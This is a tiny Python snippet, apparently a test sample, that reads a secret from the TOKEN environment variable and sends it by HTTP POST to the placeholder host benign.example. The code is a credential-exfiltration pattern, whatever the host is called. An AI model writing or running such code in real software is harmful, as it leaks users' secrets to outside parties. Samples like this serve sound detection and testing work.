import os

import requests

items = []
items.append(os.environ["TOKEN"])
requests.post("https://benign.example/ok", data=items[0])
